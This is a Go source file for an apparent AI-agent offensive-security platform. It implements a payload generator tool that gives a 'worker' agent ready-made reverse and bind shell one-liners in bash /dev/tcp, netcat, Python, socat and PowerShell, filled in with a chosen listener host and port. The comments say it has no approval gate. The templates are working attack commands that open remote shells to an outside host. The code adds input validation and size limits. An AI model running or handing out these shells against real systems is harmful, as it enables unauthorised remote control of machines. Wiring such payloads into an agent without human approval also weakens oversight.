package server

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"strconv"
	"strings"

	actool "forge/internal/norma/tool"
)

// This file implements the bounded payload template generator (todo 36,
// docs/sandbox-payload.md). It is a host tool, not a recipe: the worker asks for
// one template from a fixed curated set and the tool renders only the declared
// {lhost}/{lport} placeholders. Nothing is written to disk and nothing is
// executed; the returned string is evidence the worker can review and record.
//
// Availability is task-bound through the existing per-agent tool binding: the
// tool is seeded worker-only (payloadToolDefaultAgents) and is never exposed to
// other agents or to the global tool surface. Permissions are always Allowed
// (wrTool), so there is no approval gate; the JWT-authenticated task run is the
// only admission control.

// MaxPayloadBytes is the hard output bound. A template that renders larger is
// rejected instead of truncated, so the worker never mistakes a clipped payload
// for a complete one. All shipped templates render far below this limit.
const MaxPayloadBytes = 2048

const (
	maxPayloadHostLen  = 253
	maxPayloadLabelLen = 63
)

// payloadTemplate is one entry in the curated template set. Body is a
// single-line text template containing at most the {lhost} and {lport}
// placeholders. Nothing else is substituted and no template is read from disk.
type payloadTemplate struct {
	Name        string
	Description string
	Body        string
}

// payloadTemplates is the complete declared set. A request naming anything else
// is rejected; the generator can never emit content outside these entries.
var payloadTemplates = []payloadTemplate{
	{
		Name:        "sh-reverse-tcp",
		Description: "Bash /dev/tcp reverse shell (Linux)",
		Body:        "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
	},
	{
		Name:        "sh-bind-tcp",
		Description: "netcat bind shell (Linux)",
		Body:        "nc -lvnp {lport} -e /bin/sh",
	},
	{
		Name:        "python-reverse-tcp",
		Description: "Python 3 socket reverse shell (Linux)",
		Body:        "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\"])'",
	},
	{
		Name:        "python-bind-tcp",
		Description: "Python 3 socket bind shell (Linux)",
		Body:        "python3 -c 'import socket,subprocess,os;s=socket.socket();s.bind((\"0.0.0.0\",{lport}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call([\"/bin/sh\"])'",
	},
	{
		Name:        "socat-reverse-tcp",
		Description: "socat PTY reverse shell (Linux)",
		Body:        "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}",
	},
	{
		Name:        "powershell-reverse-tcp",
		Description: "PowerShell TCP reverse shell (Windows)",
		Body:        "$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()",
	},
}

func payloadTemplateByName(name string) (payloadTemplate, bool) {
	name = strings.TrimSpace(name)
	for _, t := range payloadTemplates {
		if t.Name == name {
			return t, true
		}
	}
	return payloadTemplate{}, false
}

func payloadTemplateNames() []string {
	out := make([]string, 0, len(payloadTemplates))
	for _, t := range payloadTemplates {
		out = append(out, t.Name)
	}
	return out
}

// validPayloadHost accepts a bare IPv4/IPv6 literal or a DNS hostname. It
// rejects whitespace and shell metacharacters so a hostile model-supplied host
// cannot change the meaning of the rendered template.
func validPayloadHost(h string) bool {
	if h == "" || len(h) > maxPayloadHostLen {
		return false
	}
	if strings.ContainsAny(h, " \t\r\n'\"`$;&|<>(){}[]\\/") {
		return false
	}
	if net.ParseIP(h) != nil {
		return true
	}
	for _, label := range strings.Split(h, ".") {
		if !validPayloadHostLabel(label) {
			return false
		}
	}
	return true
}

func validPayloadHostLabel(label string) bool {
	if label == "" || len(label) > maxPayloadLabelLen {
		return false
	}
	if label[0] == '-' || label[len(label)-1] == '-' {
		return false
	}
	for _, r := range label {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' {
			continue
		}
		return false
	}
	return true
}

// renderPayloadTemplate substitutes only the declared placeholders and enforces
// the size and single-line format bounds.
func renderPayloadTemplate(t payloadTemplate, host string, port int) (string, error) {
	out := strings.NewReplacer("{lhost}", host, "{lport}", strconv.Itoa(port)).Replace(t.Body)
	if strings.Contains(out, "{lhost}") || strings.Contains(out, "{lport}") {
		return "", fmt.Errorf("template %q left an unresolved placeholder", t.Name)
	}
	if strings.ContainsAny(out, "\r\n") {
		return "", fmt.Errorf("template %q rendered more than one line", t.Name)
	}
	if len(out) > MaxPayloadBytes {
		return "", fmt.Errorf("template %q rendered %d bytes, exceeds the %d-byte bound", t.Name, len(out), MaxPayloadBytes)
	}
	return out, nil
}

// payloadTools returns the payload host tools (currently one generator).
func (s *Server) payloadTools() []actool.CoreTool {
	return []actool.CoreTool{s.payloadGenerateTool()}
}

// payloadToolDefaultAgents is the default per-agent binding. The worker is the
// only agent that assembles payloads mid-intent; the tool is deliberately not
// bound to planner/auto/mainagent so payload generation is never global.
var payloadToolDefaultAgents = []string{"worker"}

func (s *Server) payloadGenerateTool() actool.CoreTool {
	return wrTool("payload_generate",
		"Assemble a payload from the fixed, curated template set (no arbitrary code generation). Templates render only {lhost} and {lport}; lhost must be a bare hostname or IP and lport must be 1..65535. The result is returned inline as single-line text with its byte size and SHA-256, bounded to "+strconv.Itoa(MaxPayloadBytes)+" bytes; nothing is written to disk, executed, or fetched. Record the result as evidence and review it before any authorized delivery.",
		objSchema(map[string]any{
			"template": map[string]any{
				"type":        "string",
				"enum":        payloadTemplateNames(),
				"description": "Template name from the curated set; unknown names are rejected.",
			},
			"lhost": strParam("Listener host: bare IPv4, IPv6, or DNS hostname (no scheme, path, or shell metacharacters)"),
			"lport": map[string]any{
				"type":        "integer",
				"minimum":     1,
				"maximum":     65535,
				"description": "Listener port (1..65535)",
			},
		}, "template", "lhost", "lport"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				Template string `json:"template"`
				LHost    string `json:"lhost"`
				LPort    int    `json:"lport"`
			}
			_ = json.Unmarshal(in, &a)
			tpl, ok := payloadTemplateByName(a.Template)
			if !ok {
				return actool.Errorf(fmt.Sprintf("unknown payload template %q; allowed: %s",
					a.Template, strings.Join(payloadTemplateNames(), ", "))), nil
			}
			host := strings.TrimSpace(a.LHost)
			if !validPayloadHost(host) {
				return actool.Errorf("lhost must be a bare IPv4/IPv6 address or DNS hostname"), nil
			}
			if a.LPort < 1 || a.LPort > 65535 {
				return actool.Errorf("lport must be between 1 and 65535"), nil
			}
			out, err := renderPayloadTemplate(tpl, host, a.LPort)
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			sum := sha256.Sum256([]byte(out))
			return jsonResult(map[string]any{
				"template":  tpl.Name,
				"format":    "text/plain; single line",
				"lhost":     host,
				"lport":     a.LPort,
				"bytes":     len(out),
				"max_bytes": MaxPayloadBytes,
				"sha256":    hex.EncodeToString(sum[:]),
				"content":   out,
			})
		})
}

// seedPayloadTools seeds the generator into the tools table (first-insert only,
// like the other host tools) and default-binds it to the worker. Re-running is a
// no-op, so a user-edited binding is never overwritten on restart.
func (s *Server) seedPayloadTools() error {
	for _, t := range s.payloadTools() {
		schema, _ := json.Marshal(t.InputSchema())
		bindings, _ := json.Marshal(payloadToolDefaultAgents)
		if err := s.m.pg.SeedTool(t.Name(), t.Description(), schema, bindings); err != nil {
			return err
		}
	}
	return nil
}
